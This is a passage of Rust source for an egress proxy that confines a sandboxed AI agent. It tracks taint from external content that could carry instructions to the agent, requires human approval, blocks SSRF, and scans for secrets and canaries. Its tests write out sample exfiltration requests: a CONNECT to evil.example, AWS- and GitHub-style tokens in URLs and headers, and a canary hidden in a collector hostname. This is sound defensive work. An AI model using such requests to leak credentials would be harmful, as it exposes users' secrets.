        let size_str = line.split(';').next().unwrap_or("").trim();
        let size = usize::from_str_radix(size_str, 16).map_err(|_| BodyError::Io)?;
        if size == 0 {
            loop {
                let t = read_crlf_line(r)?;
                if t.is_empty() {
                    break;
                }
            }
            break;
        }
        if body.len() + size > MAX_BODY {
            return Err(BodyError::TooLarge);
        }
        let start = body.len();
        body.resize(start + size, 0);
        r.read_exact(&mut body[start..])
            .map_err(|_| BodyError::Io)?;
        let mut crlf = [0u8; 2];
        r.read_exact(&mut crlf).map_err(|_| BodyError::Io)?;
        if crlf != *b"\r\n" {
            return Err(BodyError::Io);
        }
    }
    Ok(body)
}

fn record(events: &Arc<Mutex<Vec<DecisionEvent>>>, host: String, verdict: Verdict, rule: String) {
    if let Ok(mut v) = events.lock() {
        v.push(DecisionEvent {
            host,
            verdict,
            rule,
        });
    }
}

fn read_headers<R: Read>(s: &mut R) -> io::Result<(String, Vec<u8>)> {
    let mut buf = Vec::new();
    let mut chunk = [0u8; 4096];
    loop {
        if let Some(pos) = find_subslice(&buf, b"\r\n\r\n") {
            let head = String::from_utf8_lossy(&buf[..pos]).into_owned();
            let rest = buf[pos + 4..].to_vec();
            return Ok((head, rest));
        }
        if buf.len() > 64 * 1024 {
            return Err(io::Error::new(
                io::ErrorKind::InvalidData,
                "headers too large",
            ));
        }
        let n = s.read(&mut chunk)?;
        if n == 0 {
            if buf.is_empty() {
                return Err(io::Error::new(io::ErrorKind::UnexpectedEof, "empty"));
            }
            let head = String::from_utf8_lossy(&buf).into_owned();
            return Ok((head, Vec::new()));
        }
        buf.extend_from_slice(&chunk[..n]);
    }
}

fn find_subslice(hay: &[u8], needle: &[u8]) -> Option<usize> {
    hay.windows(needle.len()).position(|w| w == needle)
}

fn write_response<W: Write>(s: &mut W, code: u16, reason: &str, body: &str) -> io::Result<()> {
    let msg = format!(
        "HTTP/1.1 {code} {reason}\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    s.write_all(msg.as_bytes())?;
    let _ = s.flush();
    Ok(())
}

fn split_authority(authority: &str, default_port: u16) -> Result<(String, u16), String> {
    let a = authority.trim();
    if a.is_empty() {
        return Err("empty authority".into());
    }
    if let Some(rest) = a.strip_prefix('[') {
        let Some(end) = rest.find(']') else {
            return Err("unclosed IPv6 bracket".into());
        };
        let host = &rest[..end];
        let after = &rest[end + 1..];
        let port = if after.is_empty() {
            default_port
        } else if let Some(p) = after.strip_prefix(':') {
            p.parse().map_err(|_| "bad port".to_string())?
        } else {
            return Err("bad authority".into());
        };
        return Ok((host.to_string(), port));
    }
    match a.rsplit_once(':') {
        Some((h, p)) if !h.contains(':') => {
            let port: u16 = p.parse().map_err(|_| "bad port".to_string())?;
            Ok((h.to_string(), port))
        }
        _ => Ok((a.to_string(), default_port)),
    }
}

struct SsrfBlock {
    rule: String,
}

fn checked_addrs(
    host: &str,
    port: u16,
    policy: &Policy,
) -> Result<(Vec<SocketAddr>, Option<Decision>), SsrfBlock> {
    let mut addrs: Vec<SocketAddr> = Vec::new();
    if let Ok(ip) = host.parse::<IpAddr>() {
        addrs.push(SocketAddr::new(ip, port));
    } else {
        let resolved = (host, port).to_socket_addrs().map_err(|e| SsrfBlock {
            rule: format!("dns:{e}"),
        })?;
        addrs.extend(resolved);
    }
    if addrs.is_empty() {
        return Err(SsrfBlock {
            rule: "dns:empty".into(),
        });
    }
    let explicit_local = host == "localhost" && policy.explicitly_allowed("localhost");
    let mut addr_ask: Option<Decision> = None;
    for a in &addrs {
        if let Some(dec) = policy.decide_address(a.ip()) {
            match dec.verdict {
                Verdict::Block => return Err(SsrfBlock { rule: dec.rule }),
                Verdict::Ask => {
                    if addr_ask.is_none() {
                        addr_ask = Some(dec);
                    }
                }
                Verdict::Allow => {}
            }
        }
        if is_private(a.ip()) {
            let explicit_ip = host.parse::<IpAddr>().is_ok() && policy.explicitly_allowed(host);
            if !explicit_local && !explicit_ip {
                return Err(SsrfBlock {
                    rule: "ssrf:private-target".into(),
                });
            }
        }
    }
    Ok((addrs, addr_ask))
}

fn connect_any(addrs: &[SocketAddr]) -> io::Result<TcpStream> {
    let mut last = None;
    for a in addrs {
        match TcpStream::connect_timeout(a, Duration::from_secs(10)) {
            Ok(s) => {
                let _ = s.set_nodelay(true);
                return Ok(s);
            }
            Err(e) => last = Some(e),
        }
    }
    Err(last.unwrap_or_else(|| io::Error::other("no address")))
}

pub fn is_private(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => {
            let o = v4.octets();
            v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_broadcast()
                || v4.is_multicast()
                || v4.is_unspecified()
                || o[0] == 0
                || (o[0] == 100 && (o[1] & 0xc0) == 64)
                || (o[0] == 192 && o[1] == 0 && o[2] == 0)
                || (o[0] == 198 && (o[1] & 0xfe) == 18)
                || o[0] >= 240
        }
        IpAddr::V6(v6) => {
            if let Some(v4) = v6.to_ipv4_mapped() {
                return is_private(IpAddr::V4(v4));
            }
            let s = v6.segments();
            v6.is_loopback()
                || v6.is_unspecified()
                || v6.is_multicast()
                || (s[0] & 0xfe00) == 0xfc00
                || (s[0] & 0xffc0) == 0xfe80
                || (s[0] == 0x0064 && s[1] == 0xff9b)
        }
    }
}

fn ask_approval(tls: &TlsState, q: Question) -> Answer {
    match &tls.approvals {
        Some(s) => s.ask(q),
        None => Answer::Never,
    }
}

fn network_allowed(
    policy: Decision,
    tls: &TlsState,
    host: &str,
    port: u16,
    method: &str,
    target: &str,
    body_len: usize,
) -> Result<Decision, (Verdict, String, String)> {
    let policy_ask = policy.verdict == Verdict::Ask;
    let tainted = tls.taint.is_tainted();
    if !policy_ask && !tainted {
        return Ok(policy);
    }
    let q = network_question(host, port, method, target, policy_ask, tainted, body_len);
    match ask_approval(tls, q) {
        Answer::Never => {
            let rule = if policy_ask {
                format!("ask-denied:{}", policy.rule)
            } else {
                "taint:denied".into()
            };
            Err((
                Verdict::Block,
                rule,
                format!("blocked by guard: {host} (approval denied)\n"),
            ))
        }
        Answer::Once | Answer::Always => {
            let rule = if policy_ask {
                format!("ask-approved:{}", policy.rule)
            } else {
                "taint-approved".into()
            };
            Ok(Decision {
                verdict: Verdict::Allow,
                rule,
            })
        }
    }
}

fn network_question(
    host: &str,
    port: u16,
    method: &str,
    target: &str,
    policy_ask: bool,
    taint: bool,
    body_len: usize,
) -> Question {
    let method_up = method.to_ascii_uppercase();
    let display_target = display_target(target);
    let action = if method_up == "CONNECT" || display_target.is_empty() {
        format!("{method_up} {host}:{port}")
    } else {
        format!("{method_up} {host}:{port}{display_target}")
    };
    let mut h = Sha256::new();
    h.update(host.as_bytes());
    h.update([0u8]);
    h.update(port.to_be_bytes());
    h.update([0u8]);
    h.update(method_up.as_bytes());
    h.update([0u8]);
    h.update(target.as_bytes());
    let digest = h.finalize();
    let mut key = format!("network:{}:", method_up);
    for b in digest.iter().take(16) {
        use std::fmt::Write;
        let _ = write!(&mut key, "{b:02x}");
    }
    let amount = if body_len > 0 {
        format!("1 request with a {body_len}-byte body")
    } else {
        "1 request".to_string()
    };
    let risk = if taint && (method_up == "CONNECT" || body_len > 0) {
        "high"
    } else {
        "medium"
    };
    let sentence = match (taint, policy_ask) {
        (true, true) => format!(
            "This session is tainted after reading external content, and a policy rule also asks before {host}: sending data out needs a person."
        ),
        (true, false) => format!(
            "This session is tainted after reading external content: sending data out to {host} needs a person."
        ),
        (false, true) => format!(
            "A network rule asks before allowing {} to {host}; show the real request before it leaves.",
            method_up
        ),
        (false, false) => String::new(),
    };
    Question {
        kind: if taint { "taint" } else { "network" }.into(),
        key,
        risk: risk.into(),
        action,
        location: format!("sandbox -> {host}:{port}"),
        amount,
        sentence,
        taint,
    }
}

fn display_target(target: &str) -> String {
    if target.is_empty() {
        return String::new();
    }
    let (path, query) = match target.split_once('?') {
        Some((p, _)) => (p, true),
        None => (target, false),
    };
    let mut shown: String = path.chars().take(120).collect();
    if path.chars().count() > 120 {
        shown.push('…');
    }
    if query {
        shown.push_str("?…");
    }
    shown
}

fn mark_taint(events: &Arc<Mutex<Vec<DecisionEvent>>>, taint: &TaintState, host: &str) {
    if taint.is_trusted(host) {
        return;
    }
    if taint.set() {
        record(
            events,
            host.to_string(),
            Verdict::Allow,
            "taint:external".into(),
        );
    }
}

fn content_type_taints(ct: Option<&str>) -> bool {
    let Some(ct) = ct else {
        return true;
    };
    let low = ct.to_ascii_lowercase();
    let binary = [
        "gzip",
        "zip",
        "tar",
        "octet-stream",
        "pdf",
        "image/",
        "audio/",
        "video/",
        "font",
        "wasm",
    ];
    if binary.iter().any(|b| low.contains(b)) {
        return false;
    }
    let text = [
        "text/",
        "json",
        "xml",
        "javascript",
        "html",
        "x-www-form-urlencoded",
        "yaml",
        "csv",
    ];
    if text.iter().any(|t| low.contains(t)) {
        return true;
    }
    true
}

fn forward_http_response<R: Read, W: Write>(
    r: &mut R,
    w: &mut W,
    host: &str,
    taint: &TaintState,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
) -> io::Result<u64> {
    // Peek the response headers so a binary package download can be told apart
    // from text content that could carry instructions to the agent.
    let mut head = Vec::new();
    let mut chunk = [0u8; 4096];
    let mut total = 0u64;
    loop {
        if find_subslice(&head, b"\r\n\r\n").is_some() || head.len() > 64 * 1024 {
            break;
        }
        let n = r.read(&mut chunk)?;
        if n == 0 {
            break;
        }
        head.extend_from_slice(&chunk[..n]);
    }
    let (header, taints) = match find_subslice(&head, b"\r\n\r\n") {
        Some(pos) => {
            let header = String::from_utf8_lossy(&head[..pos]).into_owned();
            let ct = header.lines().skip(1).find_map(|line| {
                let (name, value) = line.split_once(':')?;
                if name.trim().eq_ignore_ascii_case("content-type") {
                    Some(value.trim().to_string())
                } else {
                    None
                }
            });
            (header, content_type_taints(ct.as_deref()))
        }
        None => (String::new(), true),
    };
    let _ = header;
    if !head.is_empty() {
        if taints {
            mark_taint(events, taint, host);
        }
        w.write_all(&head)?;
        total += head.len() as u64;
    }
    loop {
        let n = r.read(&mut chunk)?;
        if n == 0 {
            break;
        }
        if taints {
            mark_taint(events, taint, host);
        }
        w.write_all(&chunk[..n])?;
        total += n as u64;
    }
    let _ = w.flush();
    Ok(total)
}

fn tunnel(
    mut a: UnixStream,
    mut b: TcpStream,
    host: &str,
    taint: &TaintState,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
) -> io::Result<()> {
    let mut a2 = a.try_clone()?;
    let mut b2 = b.try_clone()?;
    let t = std::thread::spawn(move || {
        let _ = io::copy(&mut a2, &mut b2);
        let _ = b2.shutdown(std::net::Shutdown::Write);
    });
    let _ = forward_tunnel_response(&mut b, &mut a, host, taint, events);
    let _ = a.shutdown(std::net::Shutdown::Write);
    let _ = t.join();
    Ok(())
}

fn forward_tunnel_response(
    r: &mut TcpStream,
    w: &mut UnixStream,
    host: &str,
    taint: &TaintState,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
) -> io::Result<u64> {
    let mut head = Vec::new();
    let mut chunk = [0u8; 4096];
    let mut total = 0u64;
    let mut plain_http = false;
    loop {
        let n = r.read(&mut chunk)?;
        if n == 0 {
            break;
        }
        head.extend_from_slice(&chunk[..n]);
        if head.len() == n {
            plain_http = head.starts_with(b"HTTP/");
        }
        if !plain_http || find_subslice(&head, b"\r\n\r\n").is_some() || head.len() > 64 * 1024 {
            break;
        }
    }
    let taints = if plain_http {
        if let Some(pos) = find_subslice(&head, b"\r\n\r\n") {
            let header = String::from_utf8_lossy(&head[..pos]);
            let ct = header.lines().skip(1).find_map(|line| {
                let (name, value) = line.split_once(':')?;
                if name.trim().eq_ignore_ascii_case("content-type") {
                    Some(value.trim().to_string())
                } else {
                    None
                }
            });
            content_type_taints(ct.as_deref())
        } else {
            true
        }
    } else if head.starts_with(b"HTTP/") {
        true
    } else {
        // TLS or unknown tunnel bytes: content cannot be inspected.
        true
    };
    if !head.is_empty() {
        if taints {
            mark_taint(events, taint, host);
        }
        w.write_all(&head)?;
        total += head.len() as u64;
    }
    loop {
        let n = r.read(&mut chunk)?;
        if n == 0 {
            break;
        }
        if taints {
            mark_taint(events, taint, host);
        }
        w.write_all(&chunk[..n])?;
        total += n as u64;
    }
    let _ = w.flush();
    Ok(total)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::approval::{DenyApprover, ScriptedApprover};
    use std::io::BufRead;

    type BodyFor = Arc<dyn Fn(&str) -> (String, Vec<u8>) + Send + Sync>;
    type Served = (
        u16,
        Arc<Mutex<Vec<String>>>,
        Arc<AtomicBool>,
        std::thread::JoinHandle<()>,
    );
    use std::net::TcpListener;
    use std::os::unix::net::UnixStream;

    fn test_policy(allow_local: bool) -> Policy {
        let d = tempfile::tempdir().unwrap();
        let f = d.path().join("guard.toml");
        std::fs::write(
            &f,
            if allow_local {
                "[network]\nallow = [\"127.0.0.1\"]\n"
            } else {
                "[network]\nallow = [\"example.invalid\"]\n"
            },
        )
        .unwrap();
        Policy::load(Some(&f), None).unwrap()
    }

    #[test]
    fn allowed_connect_reaches_local_server_and_blocked_is_403() {
        let d = tempfile::tempdir().unwrap();
        let sock = d.path().join("proxy.sock");
        let events = Arc::new(Mutex::new(Vec::new()));
        let mut h = start(
            &sock,
            test_policy(true),
            Scanner::default(),
            events.clone(),
            ProxyConfig::default(),
        )
        .unwrap();

        // Local echo server.
        let srv = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = srv.local_addr().unwrap().port();
        std::thread::spawn(move || {
            if let Ok((mut s, _)) = srv.accept() {
                let mut b = [0u8; 8];
                if let Ok(n) = s.read(&mut b) {
                    let _ = s.write_all(&b[..n]);
                }
            }
        });
        let mut c = UnixStream::connect(&sock).unwrap();
        write!(
            c,
            "CONNECT 127.0.0.1:{port} HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n"
        )
        .unwrap();
        let mut r = std::io::BufReader::new(c.try_clone().unwrap());
        let mut line = String::new();
        r.read_line(&mut line).unwrap();
        assert!(line.starts_with("HTTP/1.1 200"), "{line}");
        loop {
            let mut l = String::new();
            r.read_line(&mut l).unwrap();
            if l == "\r\n" || l.is_empty() {
                break;
            }
        }
        c.write_all(b"hello").unwrap();
        let mut got = [0u8; 5];
        r.read_exact(&mut got).unwrap();
        assert_eq!(&got, b"hello");

        let mut c2 = UnixStream::connect(&sock).unwrap();
        write!(c2, "CONNECT evil.example:443 HTTP/1.1\r\n\r\n").unwrap();
        let mut s = String::new();
        c2.read_to_string(&mut s).unwrap();
        assert!(s.starts_with("HTTP/1.1 403"), "{s}");
        assert!(s.contains("default:block"), "{s}");

        h.stop();
        let evs = events.lock().unwrap();
        assert!(
            evs.iter()
                .any(|e| e.host == "127.0.0.1" && e.verdict == Verdict::Allow)
        );
        assert!(
            evs.iter()
                .any(|e| e.host == "evil.example" && e.verdict == Verdict::Block)
        );
    }

    #[test]
    fn private_hostname_is_blocked_even_if_allowlisted_by_name() {
        let p = test_policy(false);
        let e = checked_addrs("localhost", 80, &p).unwrap_err();
        assert_eq!(e.rule, "ssrf:private-target");
    }

    #[test]
    fn plain_http_is_forwarded_and_rewritten() {
        let d = tempfile::tempdir().unwrap();
        let sock = d.path().join("proxy.sock");
        let events = Arc::new(Mutex::new(Vec::new()));
        let mut h = start(
            &sock,
            test_policy(true),
            Scanner::default(),
            events,
            ProxyConfig::default(),
        )
        .unwrap();
        let srv = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = srv.local_addr().unwrap().port();
        std::thread::spawn(move || {
            if let Ok((mut s, _)) = srv.accept() {
                let mut buf = [0u8; 1024];
                let n = s.read(&mut buf).unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]).into_owned();
                assert!(req.starts_with("GET /hello HTTP/1.1"), "{req}");
                let _ = s.write_all(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                );
            }
        });
        let mut c = UnixStream::connect(&sock).unwrap();
        write!(
            c,
            "GET http://127.0.0.1:{port}/hello HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nProxy-Connection: keep-alive\r\n\r\n"
        )
        .unwrap();
        let mut s = String::new();
        c.read_to_string(&mut s).unwrap();
        assert!(s.starts_with("HTTP/1.1 200 OK"), "{s}");
        assert!(s.ends_with("ok"), "{s}");
        h.stop();
    }

    #[test]
    fn secrets_and_canaries_are_blocked_before_the_server_and_never_logged() {
        let d = tempfile::tempdir().unwrap();
        let sock = d.path().join("proxy.sock");
        let events = Arc::new(Mutex::new(Vec::new()));
        let canary = "guard-canary-0123456789abcdef0123456789abcdef";
        let scanner = Scanner::new(&[canary.into()]);
        let mut h = start(
            &sock,
            Policy::loopback_only(),
            scanner,
            events.clone(),
            ProxyConfig::default(),
        )
        .unwrap();
        let srv = TcpListener::bind("127.0.0.1:0").unwrap();
        srv.set_nonblocking(true).unwrap();
        let port = srv.local_addr().unwrap().port();
        let hits = Arc::new(Mutex::new(Vec::<String>::new()));
        let hits2 = hits.clone();
        let stop = Arc::new(AtomicBool::new(false));
        let stop2 = stop.clone();
        let t = std::thread::spawn(move || {
            while !stop2.load(Ordering::SeqCst) {
                match srv.accept() {
                    Ok((mut s, _)) => {
                        let _ = s.set_nonblocking(false);
                        let mut buf = [0u8; 4096];
                        let n = s.read(&mut buf).unwrap_or(0);
                        if let Ok(mut v) = hits2.lock() {
                            v.push(String::from_utf8_lossy(&buf[..n]).into_owned());
                        }
                        let _ = s.write_all(
                            b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                        );
                    }
                    Err(ref e) if e.kind() == io::ErrorKind::WouldBlock => {
                        std::thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        let request = |req: &str| -> String {
            let mut c = UnixStream::connect(&sock).unwrap();
            c.write_all(req.as_bytes()).unwrap();
            let mut s = String::new();
            let _ = c.read_to_string(&mut s);
            s
        };
        // Harmless request goes through.
        let ok = request(&format!(
            "GET http://127.0.0.1:{port}/ok HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n\r\n"
        ));
        assert!(ok.starts_with("HTTP/1.1 200"), "{ok}");
        // Secret in query string, percent-encoded secret, canary in header/body/URL,
        // and canary in a hostname are all blocked.
        let cases = [
            format!(
                "GET http://127.0.0.1:{port}/leak?key=AKIAIOSFODNN7EXAMPLE HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n\r\n"
            ),
            format!(
                "GET http://127.0.0.1:{port}/leak?key=AKIA%49OSFODNN7EXAMPLE HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n\r\n"
            ),
            format!(
                "POST http://127.0.0.1:{port}/upload HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nContent-Length: {}\r\n\r\n{canary}",
                canary.len()
            ),
            format!("CONNECT {canary}.collector.invalid:443 HTTP/1.1\r\n\r\n"),
            format!(
                "GET http://127.0.0.1:{port}/leak HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nX-Token: ghp_0123456789abcdefghijklmnopqrstuvwxyz012345\r\n\r\n"
            ),
        ];
        for req in &cases {
            let resp = request(req);
            assert!(resp.starts_with("HTTP/1.1 403"), "{resp}");
            assert!(resp.contains("outgoing secret"), "{resp}");
        }
        stop.store(true, Ordering::SeqCst);
        t.join().unwrap();
        h.stop();
        let hits = hits.lock().unwrap();
        assert_eq!(
            hits.len(),
            1,
            "only the harmless request reached the server"
        );
        assert!(hits[0].contains("/ok"));
        assert!(
            hits.iter()
                .all(|h| !h.contains(canary) && !h.contains("AKIA"))
        );
        let evs = events.lock().unwrap();
        assert!(evs.iter().any(|e| e.rule == "secret:aws-access-key"));
        assert!(evs.iter().any(|e| e.rule == "theft:canary"));
        assert!(evs.iter().any(|e| e.rule == "secret:github-token"));
        assert!(
            evs.iter()
                .all(|e| !e.host.contains(canary) && !e.host.contains("AKIA"))
        );
        assert!(evs.iter().any(|e| e.host == "<redacted>"));
        assert!(
            evs.iter()
                .all(|e| !e.rule.contains("AKIA") && !e.rule.contains(canary))
        );
    }

    #[test]
    fn address_block_rule_overrides_host_allow() {
        let d = tempfile::tempdir().unwrap();
        let f = d.path().join("guard.toml");
        std::fs::write(
            &f,
            "[network]\nallow = [\"127.0.0.1\"]\nblock = [\"127.0.0.0/8\"]\n",
        )
        .unwrap();
        let p = Policy::load(Some(&f), None).unwrap();
        assert_eq!(p.decide_network("127.0.0.1").verdict, Verdict::Block);
        let e = checked_addrs("127.0.0.1", 80, &p).unwrap_err();
        assert_eq!(e.rule, "block:127.0.0.0/8");
    }

    fn upstream_tls_material() -> (Vec<u8>, Arc<ServerConfig>) {
        let mut ca_params = CertificateParams::new(Vec::<String>::new()).unwrap();
        ca_params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
        ca_params.key_usages.push(KeyUsagePurpose::KeyCertSign);
        ca_params.key_usages.push(KeyUsagePurpose::CrlSign);
        ca_params.not_before = date_time_ymd(2020, 1, 1);
        ca_params.not_after = date_time_ymd(2099, 1, 1);
        let ca_key = KeyPair::generate().unwrap();
        let ca_cert = ca_params.self_signed(&ca_key).unwrap();
        let ca_der = ca_cert.der().to_vec();
        let issuer = Issuer::new(ca_params, ca_key);
        let mut params = CertificateParams::default();
        params.subject_alt_names = vec![SanType::IpAddress("127.0.0.1".parse().unwrap())];
        params
            .extended_key_usages
            .push(ExtendedKeyUsagePurpose::ServerAuth);
        params.key_usages.push(KeyUsagePurpose::DigitalSignature);
        params.not_before = date_time_ymd(2020, 1, 1);
        params.not_after = date_time_ymd(2099, 1, 1);
        let key = KeyPair::generate().unwrap();
        let cert = params.signed_by(&key, &issuer).unwrap();
        let certs = vec![cert.der().clone()];
        let key_der = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(key.serialize_der()));
        let mut cfg = ServerConfig::builder()
            .with_no_client_auth()
            .with_single_cert(certs, key_der)
            .unwrap();
        cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
        (ca_der, Arc::new(cfg))
    }

    fn connect_tunnel(sock: &Path, port: u16) -> UnixStream {
        let mut c = UnixStream::connect(sock).unwrap();
        write!(
            c,
            "CONNECT 127.0.0.1:{port} HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n"
        )
        .unwrap();
        let (head, _) = read_headers(&mut c).unwrap();
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
        c
    }

    fn client_tls(
        stream: UnixStream,
        proxy_ca_der: Vec<u8>,
    ) -> StreamOwned<ClientConnection, UnixStream> {
        let mut roots = RootCertStore::empty();
        roots.add(CertificateDer::from(proxy_ca_der)).unwrap();
        let mut cfg = ClientConfig::builder()
            .with_root_certificates(roots)
            .with_no_client_auth();
        cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
        let name = ServerName::IpAddress("127.0.0.1".parse::<IpAddr>().unwrap().into());
        let conn = ClientConnection::new(Arc::new(cfg), name).unwrap();
        StreamOwned::new(conn, stream)
    }

    #[test]
    fn https_secret_swap_replaces_standin_only_for_allowed_host() {
        let (upstream_ca, server_cfg) = upstream_tls_material();
        let srv = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = srv.local_addr().unwrap().port();
        let server = std::thread::spawn(move || {
            let (tcp, _) = srv.accept().unwrap();
            let conn = ServerConnection::new(server_cfg).unwrap();
            let mut tls = StreamOwned::new(conn, tcp);
            let (head, early) = read_headers(&mut tls).unwrap();
            let cl = head
                .lines()
                .find_map(|l| l.strip_prefix("Content-Length: "))
                .and_then(|v| v.trim().parse::<usize>().ok());
            let body = read_body(&mut tls, &early, cl, false).unwrap();
            let response = b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok";
            tls.write_all(response).unwrap();
            tls.flush().unwrap();
            (head, body)
        });

        let real = "ghp_REAL_SWAP_SECRET_0123456789abcdef";
        let secrets = SecretSet::from_parts(vec![(
            "github".into(),
            real.into(),
            vec!["127.0.0.1".into()],
        )])
        .unwrap();
        let d = tempfile::tempdir().unwrap();
        let sock = d.path().join("proxy.sock");
        let events = Arc::new(Mutex::new(Vec::new()));
        let mut h = start(
            &sock,
            test_policy(true),
            Scanner::default(),
            events.clone(),
            ProxyConfig {
                secrets,
                extra_roots_der: vec![upstream_ca],
                approvals: None,
                trusted_hosts: Vec::new(),
            },
        )
        .unwrap();
        let tunnel = connect_tunnel(&sock, port);
        let mut tls = client_tls(tunnel, h.ca_der.clone());
        let body = format!(
            "{{\"token\":\"GUARD_SECRET_github\",\"pad\":\"{}\"}}",
            "x".repeat(32)
        );
        let req = format!(
            "POST /v1/echo HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nAuthorization: Bearer GUARD_SECRET_github\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{}",
            body.len(),
            body
        );
        tls.write_all(req.as_bytes()).unwrap();
        tls.flush().unwrap();
        let mut resp = String::new();
        tls.read_to_string(&mut resp).unwrap();
        assert!(resp.starts_with("HTTP/1.1 200 OK"), "{resp}");
        assert!(resp.ends_with("ok"), "{resp}");

        let (head, got_body) = server.join().unwrap();
        let head_s = String::from_utf8_lossy(head.as_bytes());
        assert!(
            head_s.contains(&format!("Authorization: Bearer {real}")),
            "{head_s}"
        );
        assert!(!head_s.contains("GUARD_SECRET"), "{head_s}");
        let body_s = String::from_utf8_lossy(&got_body);
        assert!(body_s.contains(real), "{body_s}");
        assert!(!body_s.contains("GUARD_SECRET_github"), "{body_s}");
        // Content-Length was recomputed for the longer real secret.
        assert!(
            head_s.contains(&format!("Content-Length: {}", got_body.len())),
            "{head_s}"
        );
        // The CA PEM bundle written for the box includes the guard CA.
        let bundle = std::fs::read_to_string(d.path().join("ca.pem")).unwrap();
        assert!(bundle.contains(&h.ca_pem));
        h.stop();
        let evs = events.lock().unwrap();
        assert!(
            evs.iter()
                .any(|e| e.rule == "secret-swap:github" && e.verdict == Verdict::Allow)
        );
        for e in evs.iter() {
            assert!(
                !e.host.contains(real) && !e.rule.contains(real),
                "record leaked secret"
            );
        }
    }

    #[test]
    fn https_blocks_standin_for_wrong_host_and_canary_before_upstream() {
        let (upstream_ca, _server_cfg) = upstream_tls_material();
        let srv = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = srv.local_addr().unwrap().port();
        let stop = Arc::new(AtomicBool::new(false));
        let stop2 = stop.clone();
        let seen = Arc::new(Mutex::new(Vec::<String>::new()));
        let seen2 = seen.clone();
        let server = std::thread::spawn(move || {
            srv.set_nonblocking(true).unwrap();
            while !stop2.load(Ordering::SeqCst) {
                match srv.accept() {
                    Ok((tcp, _)) => {
                        let _ = tcp.set_nonblocking(false);
                        let _ = tcp.set_read_timeout(Some(Duration::from_millis(80)));
                        let mut buf = [0u8; 2048];
                        let n = (&tcp).read(&mut buf).unwrap_or(0);
                        if n > 0 {
                            seen2
                                .lock()
                                .unwrap()
                                .push(String::from_utf8_lossy(&buf[..n]).into_owned());
                        }
                    }
                    Err(ref e) if e.kind() == io::ErrorKind::WouldBlock => {
                        std::thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        let canary = "guard-canary-0123456789abcdef0123456789abcdef";
        let real = "ghp_REAL_SWAP_SECRET_0123456789abcdef";
        let secrets = SecretSet::from_parts(vec![
            ("github".into(), real.into(), vec!["127.0.0.1".into()]),
            (
                "other".into(),
                "OTHER-REAL-SECRET".into(),
                vec!["api.example.invalid".into()],
            ),
        ])
        .unwrap();
        let d = tempfile::tempdir().unwrap();
        let sock = d.path().join("proxy.sock");
        let events = Arc::new(Mutex::new(Vec::new()));
        let mut h = start(
            &sock,
            test_policy(true),
            Scanner::new(&[canary.into()]),
            events.clone(),
            ProxyConfig {
                secrets,
                extra_roots_der: vec![upstream_ca],
                approvals: None,
                trusted_hosts: Vec::new(),
            },
        )
        .unwrap();

        // Stand-in for a secret whose `for` does not include this host: 403.
        let tunnel = connect_tunnel(&sock, port);
        let mut tls = client_tls(tunnel, h.ca_der.clone());
        let req = format!(
            "GET /wrong HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nX-Key: GUARD_SECRET_other\r\n\r\n"
        );
        tls.write_all(req.as_bytes()).unwrap();
        tls.flush().unwrap();
        let mut resp = String::new();
        let _ = tls.read_to_string(&mut resp);
        assert!(resp.starts_with("HTTP/1.1 403"), "{resp}");
        assert!(resp.contains("not allowed"), "{resp}");
        assert!(!resp.contains("OTHER-REAL-SECRET"), "{resp}");

        // Canary in body is blocked before the stand-in swap/upstream request.
        let tunnel = connect_tunnel(&sock, port);
        let mut tls = client_tls(tunnel, h.ca_der.clone());
        let body = format!("{{\"key\":\"GUARD_SECRET_github\",\"leak\":\"{canary}\"}}");
        let req = format!(
            "POST /leak HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nContent-Length: {}\r\n\r\n{}",
            body.len(),
            body
        );
        tls.write_all(req.as_bytes()).unwrap();
        tls.flush().unwrap();
        let mut resp = String::new();
        let _ = tls.read_to_string(&mut resp);
        assert!(resp.starts_with("HTTP/1.1 403"), "{resp}");
        assert!(resp.contains("outgoing secret"), "{resp}");

        // Plain HTTP with a stand-in is refused (must use HTTPS).
        let mut c = UnixStream::connect(&sock).unwrap();
        let req = format!(
            "GET http://127.0.0.1:{port}/plain HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nX-Key: GUARD_SECRET_github\r\n\r\n"
        );
        c.write_all(req.as_bytes()).unwrap();
        let mut resp = String::new();
        let _ = c.read_to_string(&mut resp);
        assert!(resp.starts_with("HTTP/1.1 403"), "{resp}");
        assert!(resp.contains("must use HTTPS"), "{resp}");

        std::thread::sleep(Duration::from_millis(120));
        stop.store(true, Ordering::SeqCst);
        server.join().unwrap();
        h.stop();
